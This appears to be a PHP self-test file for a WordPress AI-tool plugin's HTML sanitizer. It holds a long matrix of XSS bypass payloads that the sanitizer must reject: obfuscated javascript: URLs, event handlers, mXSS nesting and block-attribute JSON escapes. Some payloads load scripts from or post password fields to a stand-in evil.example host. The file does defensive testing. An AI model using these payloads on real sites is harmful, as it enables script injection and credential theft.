<?php
/**
 * YS MCP 0.3.0-beta.9 自我測試：寫入內容的不安全 HTML（YSHtmlGuard）、允許原始 HTML 開關、只擋這次新增或修改的部分、
 * 模組前台類別撞名警告、post-create 的 categories: []、block-move 的 new_path
 *
 * 用法（DEV）：wp eval-file <外掛目錄>/tests/selftest-030b9.php --user=<有 unfiltered_html 的管理員>
 * 涵蓋：
 * 1 繞過手法矩陣：客戶站回報的 payload（段落區塊 onclick）、大小寫、空白與斜線分隔、實體（十六進位、十進位沒分號、前導零、具名、tab）、
 *   vbscript、data:text/html、script／iframe／object／embed／base／meta http-equiv、送到外站的 form／formaction、srcdoc、
 *   SVG 的 xlink:href／animate／set、mXSS（svg 裡的 style、textarea、noscript、math）、區塊屬性 JSON（javascript: 網址、\u 跳脫、
 *   實體、dynamicAttributes 成對寫法、onclick 鍵名、字串裡的 HTML、逃出引號）、core/html、區塊註解逃脫、沒關好的標籤與註解、
 *   幾個區塊接起來才形成的標籤。
 * 2 合法 HTML 照收（https、mailto、tel、相對、錨點、srcset、style、本站與相對的 form、data:image、template、svg、video、core/embed…）。
 * 3 客戶站回報的 payload 走 block-insert：拒收、訊息寫位置、區塊名、屬性；內容沒動。
 * 4 綁定帳號有 unfiltered_html 照樣拒收：post-create、post-update（content、title）、block-update（attributes、inner_html）、核准前驗證。
 * 5 每條寫入路徑：選單項目、Navigation（update、link-add）、GreenShift page-create（有裝時）、媒體、rest-request（文章類與其他路由、
 *   update_item 跟舊值比）、留言回覆、分類項目、content-update（模型）、option-update（含舊值）、site-identity、post-meta、
 *   Woo／Elementor／YS CART 的描述檢查、check_value、block-move／duplicate／delete／insert 碰到既有的不安全 HTML。
 * 6 允許原始 HTML（ys_mcp_settings 的 allow_raw_html）：預設關、保護欄位；打開後不經 MCP 流程照樣拒收、核准前記成待核准、
 *   沒核准拒收、核准後才收、不接受的工具照樣拒收、沒有 unfiltered_html 拒收；核准預覽紅色列；YSToolCaller 完整流程（自動授權也強制開單）。
 * 7 只擋這次新增或修改的部分：block-update merge 沿用的殘留鍵只警告、這次送的無效鍵照擋、null 刪鍵（含 x.子鍵 點路徑）、
 *   點路徑的限制；post-update 沒變的區塊只警告、改過的區塊照擋、只搬位置不算改；搭配安全檢查（merge、post-update 各一組）。
 * 8 post-create／post-update 的 categories、tags：類型沒有該分類法時空陣列當沒給，非空回 terms-assign 提示與可用分類法。
 * 9 block-move 的 new_path（index 以移動前的樹為準）與工具說明。
 * 10 模組前台 .css 的類別（css_selector_classes、front_css_classes 快取）撞到 local 類別名：只警告 local_name_in_module_css。
 * 11 文件與版本。
 * 12 獨立審查找到的繞法：svg 疊兩層 style、容器標籤（noscript、iframe、object）的內容算進比對、action 前的控制字元、
 *   逃出引號後沒關好的屬性、超過 300 處、太深的值、小工具的 form_data／instance.encoded、JSON 裡的網址（data-wp-context、
 *   JSON 字串）、舊發現的偽裝（同元素換屬性、外站表單換欄位、JSON 舊值換屬性、沒關好的標籤前面多塞）、GreenShift 私用區字元變多、
 *   核准綁定（只放行核准單記的發現）；補的寫入路徑（greenshift-page-create 與 navigation 的標題、post-duplicate、多語系譯文、
 *   Elementor 設定、YS CART 紀錄／設定／商品名稱／規格／add-on、媒體 alt、Woo 訂單筆記）。
 * 自建的東西一律帶 ysmcp03 前綴：wp-content/plugins/ysmcp03-b9-css（沒有外掛標頭的暫時資料夾）、標題 ysmcp03-b9-* 的文章、頁面、附件、
 * Navigation、選單項目（含修訂版本、留言、meta）、選單 ysmcp03-b9-menu、標籤 ysmcp03-b9-*、option ysmcp03_b9_*、代理 ysmcp03-b9-agent
 * （含核准單與稽核）、快取表裡提到 ysmcp03-b9／ysmcp03b9 的列。暫時改 allow_raw_html 與網站標語（先記原值，測完還原），結束時讀回比對。
 * 每項印 PASS／FAIL／SKIP；有 FAIL 以 1 結束。紅的那輪（0.3.0-beta.8）新類別、新方法不存在時，該項以例外記 FAIL，不會中斷整個檔。
 *
 * @package YangSheep\MCP
 */

defined( 'ABSPATH' ) || exit;

use YangSheep\MCP\Agents\YSAgentRepository;
use YangSheep\MCP\Agents\YSGrantRepository;
use YangSheep\MCP\Approvals\YSApprovalPreview;
use YangSheep\MCP\Approvals\YSApprovalRepository;
use YangSheep\MCP\Auth\YSRequestContext;
use YangSheep\MCP\Database\YSCacheStore;
use YangSheep\MCP\Database\YSSettings;
use YangSheep\MCP\Database\YSTableMaker;
use YangSheep\MCP\Security\YSErrorSanitizer;
use YangSheep\MCP\Security\YSHtmlGuard;
use YangSheep\MCP\Server\YSToolCaller;
use YangSheep\MCP\Server\YSToolCatalog;
use YangSheep\MCP\Tools\Content\YSContentModels;
use YangSheep\MCP\Tools\Content\YSContentTools;
use YangSheep\MCP\Tools\Core\YSBlockTools;
use YangSheep\MCP\Tools\Core\YSCommentTools;
use YangSheep\MCP\Tools\Core\YSMediaWriteTools;
use YangSheep\MCP\Tools\Core\YSMenuTools;
use YangSheep\MCP\Tools\Core\YSNavigationTools;
use YangSheep\MCP\Tools\Core\YSOptionTools;
use YangSheep\MCP\Tools\Core\YSPostLifecycleTools;
use YangSheep\MCP\Tools\Core\YSPostMetaTools;
use YangSheep\MCP\Tools\Core\YSPostTools;
use YangSheep\MCP\Tools\Core\YSRestTools;
use YangSheep\MCP\Tools\Core\YSSettingsTools;
use YangSheep\MCP\Tools\Core\YSTermWriteTools;
use YangSheep\MCP\Tools\Elementor\YSElementorRules;
use YangSheep\MCP\Tools\GreenShift\YSGsBlockText;
use YangSheep\MCP\Tools\GreenShift\YSGsEnvironment;
use YangSheep\MCP\Tools\GreenShift\YSGsReadTools;
use YangSheep\MCP\Tools\GreenShift\YSGsWriteTools;
use YangSheep\MCP\Tools\Modules\YSModuleBlockRules;
use YangSheep\MCP\Tools\Modules\YSModuleDetector;
use YangSheep\MCP\Tools\Modules\YSModuleOptionGuard;
use YangSheep\MCP\Tools\Modules\YSModuleRegistrations;
use YangSheep\MCP\Tools\Modules\YSModuleRegistry;
use YangSheep\MCP\Tools\Multilingual\YSMultilingualWriter;
use YangSheep\MCP\Tools\WooCommerce\YSWooHelper;
use YangSheep\MCP\Tools\WooCommerce\YSWooOrderTools;
use YangSheep\MCP\Tools\YSCart\YSCartAddonTools;
use YangSheep\MCP\Tools\YSCart\YSCartFormOps;
use YangSheep\MCP\Tools\YSCart\YSCartProductTools;
use YangSheep\MCP\Tools\YSCart\YSCartWriteTools;

$b9_fail  = 0;
$b9_pass  = 0;
$b9_skip  = 0;
$b9_check = static function ( string $label, bool $ok, string $extra = '' ) use ( &$b9_fail, &$b9_pass ): void {
	if ( $ok ) {
		++$b9_pass;
		echo "PASS  {$label}\n";
	} else {
		++$b9_fail;
		echo "FAIL  {$label}" . ( '' !== $extra ? '  (' . mb_substr( $extra, 0, 900 ) . ')' : '' ) . "\n";
	}
};
$b9_skipped = static function ( string $label, string $why ) use ( &$b9_skip ): void {
	++$b9_skip;
	echo "SKIP  {$label}（{$why}）\n";
};
$b9_try = static function ( string $label, callable $fn ) use ( $b9_check ): void {
	try {
		$r = $fn();
		$b9_check( $label, true === $r, is_string( $r ) ? $r : '' );
	} catch ( \Throwable $e ) {
		$b9_check( $label . '（例外 ' . get_class( $e ) . '：' . mb_substr( $e->getMessage(), 0, 300 ) . ' @' . basename( $e->getFile() ) . ':' . $e->getLine() . '）', false );
	}
};
$b9_json = static fn( $v ): string => is_wp_error( $v ) ? $v->get_error_code() . '：' . $v->get_error_message() : (string) wp_json_encode( $v, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES );
$b9_put  = static function ( string $path, string $body ): bool {
	return wp_mkdir_p( dirname( $path ) ) && false !== file_put_contents( $path, $body ); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents
};
$b9_call = static function ( string $class, string $method, array $args ) {
	$m = new \ReflectionMethod( $class, $method );
	if ( PHP_VERSION_ID < 80100 ) {
		$m->setAccessible( true ); // 8.1 起不用（8.5 起呼叫會有棄用警告）。
	}
	return $m->invokeArgs( null, $args );
};
$b9_read   = static fn( string $rel ): string => (string) file_get_contents( YS_MCP_PLUGIN_DIR . $rel ); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_get_contents_file_get_contents
$b9_err    = static fn( $r, string $code ): bool => is_wp_error( $r ) && $code === $r->get_error_code();
$b9_msg    = static fn( $r ): string => is_wp_error( $r ) ? (string) $r->get_error_message() : '';
$b9_unsafe = 'ys_mcp_unsafe_html';
$b9_warn   = static fn( $r ): string => is_array( $r ) ? implode( "\n", array_map( 'strval', (array) ( $r['warnings'] ?? [] ) ) ) : '';
$b9_p      = static fn( string $html ): string => '<!-- wp:paragraph -->' . $html . '<!-- /wp:paragraph -->';
$b9_count  = static function ( string $title ): int {
	global $wpdb;
	return (int) $wpdb->get_var( $wpdb->prepare( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_title = %s AND post_type <> 'revision'", $title ) ); // phpcs:ignore WordPress.DB
};
// 建一篇內容原樣存的文章（管理員有 unfiltered_html 時 wp_insert_post 不過濾；萬一被改了就直接寫回，當作「之前就存在的內容」）。
$b9_insert = static function ( string $title, string $content, string $type = 'post', string $status = 'draft' ): int {
	global $wpdb;
	$id = (int) wp_insert_post(
		wp_slash(
			[
				'post_type'    => $type,
				'post_title'   => $title,
				'post_status'  => $status,
				'post_content' => $content,
			]
		)
	);
	if ( $id > 0 && (string) get_post( $id )->post_content !== $content ) {
		$wpdb->update( $wpdb->posts, [ 'post_content' => $content ], [ 'ID' => $id ], [ '%s' ], [ '%d' ] ); // phpcs:ignore WordPress.DB
		clean_post_cache( $id );
	}
	return $id;
};
$b9_content = static function ( int $id ): string {
	clean_post_cache( $id );
	$post = get_post( $id );
	return $post instanceof \WP_Post ? (string) $post->post_content : '';
};
$b9_hash  = static fn( int $id ): string => md5( $b9_content( $id ) );
$b9_node  = static function ( string $content, string $path ): ?array {
	$tree = YSGsBlockText::tokenize( $content );
	return is_array( $tree ) ? YSGsBlockText::find( $tree, '', $path ) : null;
};
$b9_block_at = static function ( string $content, string $path ) use ( $b9_node ): string {
	$node = $b9_node( $content, $path );
	return null === $node ? '' : substr( $content, (int) $node['start'], (int) $node['end'] - (int) $node['start'] );
};
$b9_ab = static fn( string $name ) => function_exists( 'wp_get_ability' ) ? wp_get_ability( $name ) : null;

if ( ! current_user_can( 'manage_options' ) ) {
	echo "FAIL  要用管理員執行：wp eval-file … --user=<管理員>\n\n合計：0 通過，1 失敗\n";
	exit( 1 );
}

global $wpdb;
$b9_admin = get_current_user_id();
$b9_slug  = 'ysmcp03-b9-css';
$b9_dir   = WP_PLUGIN_DIR . '/' . $b9_slug;
$b9_file  = $b9_dir . '/' . $b9_slug . '.php';
$b9_name  = 'ysmcp03 b9 模組';
$b9_block = 'ysmcp03b9/sec';
if ( file_exists( $b9_dir ) || is_link( $b9_dir ) ) {
	echo "FAIL  暫時資料夾已存在（上次沒清乾淨？）：{$b9_dir}，停止\n\n合計：0 通過，1 失敗\n";
	exit( 1 );
}
if ( \WP_Block_Type_Registry::get_instance()->is_registered( $b9_block ) ) {
	echo "FAIL  區塊 {$b9_block} 已經註冊（不是這個測試建的），停止\n\n合計：0 通過，1 失敗\n";
	exit( 1 );
}
$b9_left_sql = $wpdb->prepare( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_title LIKE %s", $wpdb->esc_like( 'ysmcp03-b9-' ) . '%' ); // phpcs:ignore WordPress.DB
if ( (int) $wpdb->get_var( $b9_left_sql ) > 0 ) { // phpcs:ignore WordPress.DB
	echo "FAIL  已經有標題 ysmcp03-b9-* 的文章（上次沒清乾淨？），停止\n\n合計：0 通過，1 失敗\n";
	exit( 1 );
}
// 不新增 wp_options 列：測前測後比 option 名稱（非 transient、名稱提到 ys_mcp 或 ysmcp03）。
$b9_opt_sql   = "SELECT option_name FROM {$wpdb->options} WHERE option_name NOT LIKE '\\_transient\\_%' AND option_name NOT LIKE '\\_site\\_transient\\_%' AND ( option_name LIKE '%ys\\_mcp%' OR option_name LIKE '%ysmcp03%' ) ORDER BY option_name";
$b9_opt_names = (array) $wpdb->get_col( $b9_opt_sql ); // phpcs:ignore WordPress.DB
// 允許原始 HTML 開關（ys_mcp_settings 資料表）與網站標語：先記原值。
$b9_settings_table = YSTableMaker::table( 'settings' );
$b9_raw_row_sql    = $wpdb->prepare( "SELECT setting_value FROM {$b9_settings_table} WHERE setting_key = %s", 'allow_raw_html' ); // phpcs:ignore WordPress.DB
$b9_raw_row        = $wpdb->get_var( $b9_raw_row_sql ); // phpcs:ignore WordPress.DB
$b9_tagline        = (string) get_option( 'blogdescription' );
$b9_set_raw        = static function ( int $on ): void {
	YSSettings::set( 'allow_raw_html', $on );
	YSSettings::flush_cache();
};

// ─── 暫時模組（沒有外掛標頭；只 include 進這個程序）───
$b9_source     = "<?php\n/**\n * ysmcp03 自我測試的暫時模組（tests/selftest-030b9.php 建立、結束時刪除；沒有外掛標頭）。\n */\n"
	. "defined( 'ABSPATH' ) || exit;\n\n"
	. "add_action(\n\t'ys_mcp_register',\n\tstatic function ( \$registrar ) {\n"
	. "\t\t\$cfg = \$GLOBALS['ysmcp03_b9_cfg'] ?? null;\n"
	. "\t\tif ( is_array( \$cfg ) ) {\n\t\t\t\$GLOBALS['ysmcp03_b9_result'] = \$registrar->module( 'ysmcp03-b9-css', \$cfg );\n\t\t}\n\t}\n);\n";
$b9_block_json = [
	'$schema'    => 'https://schemas.wp.org/trunk/block.json',
	'apiVersion' => 3,
	'name'       => $b9_block,
	'title'      => 'ysmcp03 b9 區段',
	'category'   => 'widgets',
	'attributes' => [
		'kind'  => [
			'type'    => 'string',
			'default' => '',
		],
		'title' => [ 'type' => 'string' ],
		'num'   => [ 'type' => 'integer' ],
		'link'  => [ 'type' => 'string' ],
		// 物件屬性、沒有 properties：子鍵寫在 block_docs（picks：x.count、x.layout）。
		'x'     => [ 'type' => 'object' ],
	],
];
$b9_args       = [
	'contract'       => 1,
	'name'           => $b9_name,
	'class_prefixes' => [ 'ysmcp03b9r-' ],
	'block_docs'     => [
		$b9_block => "內容區段，kind 決定版型。共同欄位：title、num、link。x.開頭的鍵存在屬性 x 物件裡。\n- picks：精選（卡片）：x.count、x.layout",
	],
];
// 模組前台 CSS：註解、url()、選擇器裡的字串不算；@media 裡的算。
$b9_front_css  = "/* .ysmcp03-b9-comment { color: red } */\n.ysmcp03-b9-card{margin:0}\n.ysmcp03b9r-hero .ysmcp03-b9-title:hover{color:red}\n"
	. "@media (max-width:600px){.ysmcp03-b9-mq{display:none}}\na[href$=\".ysmcp03-b9-attr\"]{color:red}\n.ysmcp03-b9-bg{background:url(.ysmcp03-b9-url.png)}\n";
$b9_reload     = static function () use ( $b9_args ): void {
	$GLOBALS['ysmcp03_b9_cfg']    = $b9_args;
	$GLOBALS['ysmcp03_b9_result'] = null;
	YSModuleRegistrations::reset( true );
	YSModuleRegistry::reset();
	YSModuleDetector::reset();
	YSModuleOptionGuard::reset();
	YSContentModels::reset();
	YSPostTools::reset_type_cache();
	YSModuleBlockRules::reset();
	YSModuleRegistrations::collect();
};
$b9_mk     = static fn( array $attrs ): string => '<!-- wp:' . $b9_block . ' ' . serialize_block_attributes( $attrs ) . ' /-->';
$b9_gs_on  = YSGsEnvironment::available() && \WP_Block_Type_Registry::get_instance()->is_registered( 'greenshift-blocks/element' );
$b9_gs_el  = static function (): string {
	$attrs = [
		'id'        => 'gsbp-b9a0001',
		'localId'   => 'gsbp-b9a0001',
		'tag'       => 'div',
		'type'      => 'inner',
		'className' => 'alignfull',
	];
	return '<!-- wp:greenshift-blocks/element ' . serialize_block_attributes( $attrs ) . ' --><div class="alignfull"></div><!-- /wp:greenshift-blocks/element -->';
};
$b9_allow  = static function ( array $blocks ) use ( $b9_block ): array {
	return array_merge( $blocks, [ $b9_block, 'core/paragraph' ] );
};
// content-update 用的模型（只在這個程序註冊）。
$b9_models = static function ( $models ) {
	$models                     = is_array( $models ) ? $models : [];
	$models['ysmcp03-b9-json'] = [
		'label'      => 'ysmcp03 b9 JSON 測試模型',
		'post_types' => [ 'post' ],
		'meta_key'   => '_ysmcp03_b9_blocks',
		'format'     => 'json',
		'keys'       => [ 'id' => 'id', 'type' => 'type', 'data' => 'data' ],
		'schema'     => [ 'note' => [ 'label' => 'Note', 'fields' => [ 'text' => 'richtext' ] ] ],
	];
	return $models;
};
$b9_agent = 0;
$b9_menu  = 0;

try {
	// ═══════════════ 0. 前提 ═══════════════
	$b9_check(
		'[0] 前提：執行的管理員有 unfiltered_html（網站沒有 DISALLOW_UNFILTERED_HTML）',
		current_user_can( 'unfiltered_html' ),
		'unfiltered_html=' . ( current_user_can( 'unfiltered_html' ) ? 'yes' : 'no' )
	);
	$b9_made = $b9_put( $b9_file, $b9_source )
		&& $b9_put( $b9_dir . '/blocks/sec/block.json', (string) wp_json_encode( $b9_block_json, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_PRETTY_PRINT ) )
		&& $b9_put( $b9_dir . '/assets/css/front.css', $b9_front_css );
	if ( ! $b9_made ) {
		throw new \RuntimeException( '建不了暫時模組檔' );
	}
	require_once $b9_file;
	$b9_type = register_block_type( $b9_dir . '/blocks/sec' );
	YSModuleRegistry::verify_sources( false );
	$b9_reload();
	$b9_mod = YSModuleRegistrations::module( $b9_slug );
	$b9_check(
		'[0] 前提：暫時模組收下（active）、區塊 ysmcp03b9/sec 已註冊並歸給這個模組',
		true === ( $GLOBALS['ysmcp03_b9_result'] ?? null ) && 'active' === ( $b9_mod['status'] ?? '' ) && $b9_type instanceof \WP_Block_Type && $b9_slug === YSModuleRegistry::module_of_block( $b9_block ),
		$b9_json( [ $GLOBALS['ysmcp03_b9_result'] ?? null, $b9_mod['status'] ?? null, $b9_mod['rejected'] ?? null ] )
	);
	$b9_set_raw( 0 );

	// ═══════════════ 1. 繞過手法矩陣（整篇內容的檢查：YSBlockTools::check_content，post-create／post-update 共用）═══════════════
	$b9_long_js = '';
	foreach ( str_split( 'javascript:' ) as $b9_ch ) {
		$b9_long_js .= '&#' . ord( $b9_ch ) . ';';
	}
	$b9_bad = [
		'回報的 payload：段落區塊的 onclick'                       => '<!-- wp:paragraph --><p onclick="alert(1)">x</p><!-- /wp:paragraph -->',
		'事件屬性大寫 ONCLICK'                                  => '<P ONCLICK="alert(1)">x</P>',
		'事件屬性前是換行'                                         => "<p\nonclick=\"alert(1)\">x</p>",
		'事件屬性前是斜線 <p/onclick>'                              => '<p/onclick="alert(1)">x</p>',
		'等號前後換行'                                           => "<p onclick\n=\n\"alert(1)\">x</p>",
		'沒有引號的 onerror'                                     => '<img src=x onerror=alert(1)>',
		'<img/src/onerror>'                                 => '<img/src/onerror=alert(1)>',
		'frameset onload'                                   => '<frameset onload=alert(1)>',
		'javascript: 大小寫混寫'                                 => '<a href="JaVaScRiPt:alert(1)">x</a>',
		'javascript: 前有空白'                                  => '<a href="  javascript:alert(1)">x</a>',
		'javascript: 中間夾 &#x09;（tab 實體）'                   => '<a href="java&#x09;script:alert(1)">x</a>',
		'javascript: 中間夾 &Tab;'                            => '<a href="jav&Tab;ascript:alert(1)">x</a>',
		'javascript: 中間夾 &#x0A;（換行實體）'                     => '<a href="jav&#x0A;ascript:alert(1)">x</a>',
		'&#x6A;avascript:（十六進位實體）'                         => '<a href="&#x6A;avascript:alert(1)">x</a>',
		'&#106avascript:（十進位沒有分號）'                         => '<a href="&#106avascript:alert(1)">x</a>',
		'&#0000106;avascript:（前導零）'                        => '<a href="&#0000106;avascript:alert(1)">x</a>',
		'javascript&colon;（具名實體）'                          => '<a href="javascript&colon;alert(1)">x</a>',
		'整段 javascript: 都用實體'                               => '<a href="' . $b9_long_js . 'alert(1)">x</a>',
		'vbscript:'                                         => '<a href="vbscript:msgbox(1)">x</a>',
		'data:text/html;base64'                             => '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
		'DATA: TEXT/HTML（大寫、冒號後空白）'                      => '<a href="DATA: TEXT/HTML,x">x</a>',
		'任何屬性的 javascript:（isindex action）'               => '<isindex action="javascript:alert(1)">',
		'srcset 其中一段是 javascript:'                         => '<img src="https://example.com/a.jpg" srcset="https://example.com/a.jpg 1x, javascript:alert(1) 2x" alt="">',
		'<script>'                                          => '<script>alert(1)</script>',
		'<script src> 外部檔'                                 => '<script src="https://evil.example/x.js"></script>',
		'<iframe>'                                          => '<iframe src="https://example.com/"></iframe>',
		'<iframe srcdoc>'                                   => '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
		'<object>'                                          => '<object data="https://example.com/x.swf"></object>',
		'<embed>'                                           => '<embed src="https://example.com/x.swf">',
		'<base>'                                            => '<base href="https://evil.example/">',
		'<meta http-equiv=refresh>'                         => '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
		'<form> 送到外站'                                      => '<form action="https://evil.example/collect"><input name="pw"></form>',
		'<form> 送到 //外站'                                   => '<form action="//evil.example/collect"><input name="pw"></form>',
		'formaction 送到外站'                                  => '<form><button formaction="https://evil.example/">送出</button></form>',
		'SVG xlink:href javascript:'                        => '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
		'SVG animate 改寫 href'                               => '<svg><animate attributeName="href" values="javascript:alert(1)"/></svg>',
		'SVG set 改寫 href'                                   => '<svg><set attributeName="href" to="javascript:alert(1)"/></svg>',
		'mXSS：svg 裡的 style'                                 => '<svg><style><img src=x onerror=alert(1)></style></svg>',
		'mXSS：textarea 包住'                                 => '<svg><textarea><img src=x onerror=alert(1)></textarea></svg>',
		'mXSS：noscript'                                     => '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
		'mXSS：math／mglyph／style（沒關）'                       => '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
		'區塊屬性 JSON：url 是 javascript:'                       => '<!-- wp:button {"url":"javascript:alert(1)"} /-->',
		'區塊屬性 JSON：j 寫成 JSON 的 unicode 跳脫（反斜線 u006a）'    => '<!-- wp:button {"url":"' . '\\' . 'u006aavascript:alert(1)"} /-->',
		'區塊屬性 JSON：實體 &#x6A;'                              => '<!-- wp:button {"url":"&#x6A;avascript:alert(1)"} /-->',
		'區塊屬性 JSON：dynamicAttributes 成對 {name: onclick}'   => '<!-- wp:greenshift-blocks/element {"dynamicAttributes":[{"name":"onclick","value":"alert(1)"}]} /-->',
		'區塊屬性 JSON：["onclick", …] 成對'                      => '<!-- wp:ysmcp03b9/none {"attr":["onclick","alert(1)"]} /-->',
		'區塊屬性 JSON：鍵名 onclick'                              => '<!-- wp:ysmcp03b9/none {"onclick":"alert(1)"} /-->',
		'區塊屬性 JSON：鍵名 onClick（駝峰）'                         => '<!-- wp:ysmcp03b9/none {"onClick":"alert(1)"} /-->',
		'區塊屬性 JSON：字串裡的 HTML（<img onerror>）'      => '<!-- wp:heading {"content":"<img src=x onerror=alert(1)>"} /-->',
		'區塊屬性 JSON：逃出引號（值是 a" onmouseover="…，JSON 裡寫反斜線引號）' => '<!-- wp:ysmcp03b9/none {"cls":"a' . '\\' . '" onmouseover=' . '\\' . '"alert(1)"} /-->',
		'區塊屬性 JSON：逃出引號（引號寫成反斜線 u0022）'                 => '<!-- wp:ysmcp03b9/none {"cls":"a' . '\\' . 'u0022 onmouseover=' . '\\' . 'u0022alert(1)"} /-->',
		'core/html 區塊'                                      => '<!-- wp:html --><div onmouseover="alert(1)">x</div><!-- /wp:html -->',
		'區塊註解逃脫（屬性字串裡的 -->）'                              => '<!-- wp:paragraph {"x":"--><img src=x onerror=alert(1)>"} --><p>x</p><!-- /wp:paragraph -->',
		'沒關好的標籤（會吃掉後面的 HTML）'                              => '<p>x</p><a href="https://example.com/',
		'幾個區塊的 HTML 接起來才形成的標籤'                            => '<!-- wp:paragraph --><p>x</p><img src=x <!-- /wp:paragraph -->' . "\n" . '<!-- wp:paragraph -->onerror=alert(1)><!-- /wp:paragraph -->',
	];
	foreach ( $b9_bad as $b9_label => $b9_payload ) {
		$b9_try(
			'[1] 擋：' . $b9_label,
			static function () use ( $b9_payload, $b9_err, $b9_unsafe, $b9_json ) {
				$r = YSBlockTools::check_content( $b9_payload, [ 'field' => 'content' ] );
				return $b9_err( $r, $b9_unsafe ) ? true : $b9_json( $r );
			}
		);
	}
	$b9_try(
		'[1] 錯誤訊息：寫欄位、區塊路徑與名稱、標籤與屬性；經 YSErrorSanitizer（回給 AI）後還在',
		static function () use ( $b9_msg, $b9_json ) {
			$r   = YSBlockTools::check_content( '<!-- wp:paragraph --><p>a</p><!-- /wp:paragraph -->' . "\n\n" . '<!-- wp:paragraph --><p onclick="alert(1)">x</p><!-- /wp:paragraph -->', [ 'field' => 'content' ] );
			$ai  = YSErrorSanitizer::clean( $b9_msg( $r ) );
			$ok  = false !== strpos( $ai, 'content' ) && false !== strpos( $ai, '1 wp:core/paragraph' ) && false !== strpos( $ai, '‹p›' ) && false !== strpos( $ai, 'onclick' );
			return $ok ? true : $b9_json( [ $r, $ai ] );
		}
	);
	$b9_try(
		'[1] 擋：區塊屬性 JSON 沒跳脫的引號（{"cls":"a" onmouseover="…"} 不是合法 JSON）照樣拒收（屬性 JSON 解析失敗；WordPress 解析時整個屬性變 null、註解不會輸出到前台）',
		static function () use ( $b9_json ) {
			$r = YSBlockTools::check_content( '<!-- wp:ysmcp03b9/none {"cls":"a" onmouseover="alert(1)"} /-->', [ 'field' => 'content' ] );
			return is_wp_error( $r ) && false !== strpos( $r->get_error_message(), 'JSON 解析失敗' ) ? true : $b9_json( $r );
		}
	);

	// ═══════════════ 2. 合法 HTML 照收 ═══════════════
	$b9_home = untrailingslashit( home_url() );
	$b9_good = [
		'https 連結（含 &amp;）'              => '<p><a href="https://example.com/?a=1&amp;b=2">x</a></p>',
		'mailto、tel'                      => '<p><a href="mailto:a@example.com">信</a> <a href="tel:+886212345678">電話</a></p>',
		'相對網址、錨點、查詢字串'                   => '<p><a href="/about/">關於</a> <a href="#top">頂</a> <a href="?s=x">搜</a></p>',
		'srcset（全部 https）'               => '<img src="https://example.com/a.jpg" srcset="https://example.com/a.jpg 1x, https://example.com/b.jpg 2x" alt="">',
		'style 屬性（含 url(https)）'          => '<p style="color:red;background:url(https://example.com/a.png)">x</p>',
		'‹style› 樣式'                     => '<style>.ysmcp03-b9-x{color:red}</style>',
		'相對網址的 form'                      => '<form action="/search" method="get"><input name="s"><button type="submit">搜尋</button></form>',
		'送到本站的 form'                      => '<form action="' . $b9_home . '/contact/" method="post"><input name="n"></form>',
		'沒有 action 的 form'                => '<form><input name="q"></form>',
		'文字裡的 javascript:'                => '<p>javascript: 是程式語言，vbscript: 也是</p>',
		'網址路徑裡的 javascript:'              => '<a href="https://example.com/javascript:foo">x</a>',
		'data:image'                      => '<img src="data:image/png;base64,iVBORw0KGgo=" alt="">',
		'‹template›'                      => '<template><p>x</p></template>',
		'svg 圖形'                          => '<svg viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg"><path d="M0 0h10v10z"/></svg>',
		'svg 裡的 https 連結'                 => '<svg><a href="https://example.com/"><text>x</text></a></svg>',
		'video、audio'                     => '<video controls src="https://example.com/a.mp4" poster="https://example.com/a.jpg"></video><audio controls src="https://example.com/a.mp3"></audio>',
		'details／summary'                 => '<details open><summary>標題</summary><p>內容</p></details>',
		'屬性值裡的 onclick= 文字'              => '<p data-note="onclick=alert(1) 只是文字" title="on click">x</p>',
		'跳脫過的 ‹script› 文字'                => '<p>&lt;script&gt;alert(1)&lt;/script&gt; 是範例</p><code>&lt;img onerror&gt;</code>',
		'link stylesheet、meta description' => '<link rel="stylesheet" href="https://example.com/a.css"><meta name="description" content="x">',
		'target=_blank rel=noopener'      => '<a href="https://example.com/" target="_blank" rel="noopener">x</a>',
		'core/embed（YouTube）'             => '<!-- wp:embed {"url":"https://www.youtube.com/watch?v=abc","type":"video","providerNameSlug":"youtube"} --><figure class="wp-block-embed is-type-video is-provider-youtube"><div class="wp-block-embed__wrapper">https://www.youtube.com/watch?v=abc</div></figure><!-- /wp:embed -->',
		'核心區塊與一般屬性'                       => '<!-- wp:heading {"level":2,"className":"is-style-x"} --><h2 class="wp-block-heading is-style-x">標題</h2><!-- /wp:heading -->',
		'屬性 JSON：https、onSale、引號文字'       => '<!-- wp:ysmcp03b9/none ' . serialize_block_attributes( [ 'url' => 'https://example.com/', 'onSale' => 'yes', 'openInNewTab' => true, 'label' => '他說 "你好"', 'img' => 'data:image/png;base64,iVBORw0KGgo=' ] ) . ' /-->',
	];
	foreach ( $b9_good as $b9_label => $b9_payload ) {
		$b9_try(
			'[2] 照收：' . $b9_label,
			static function () use ( $b9_payload, $b9_json ) {
				$r = YSHtmlGuard::check_document( $b9_payload, '', 'content' );
				return [] === $r ? true : $b9_json( $r );
			}
		);
	}
	$b9_try(
		'[2] post-create：合法的 HTML（form、svg、style、data:image、core/embed、段落）照建，內容原樣存',
		static function () use ( $b9_good, $b9_p, $b9_json ) {
			$content = $b9_p( '<p>前言 <a href="https://example.com/">連結</a></p>' ) . "\n\n" . $b9_good['core/embed（YouTube）'] . "\n\n"
				. '<!-- wp:html -->' . $b9_good['相對網址的 form'] . $b9_good['svg 圖形'] . $b9_good['‹style› 樣式'] . $b9_good['data:image'] . '<!-- /wp:html -->';
			$r       = YSPostTools::create_post( [ 'title' => 'ysmcp03-b9-good', 'content' => $content ] );
			if ( is_wp_error( $r ) ) {
				return $b9_json( $r );
			}
			$post = get_post( (int) ( $r['post']['id'] ?? 0 ) );
			return $post instanceof \WP_Post && $content === $post->post_content ? true : $b9_json( [ $r, $post ? $post->post_content : null ] );
		}
	);

	// ═══════════════ 3. 回報的 payload 走 block-insert ═══════════════
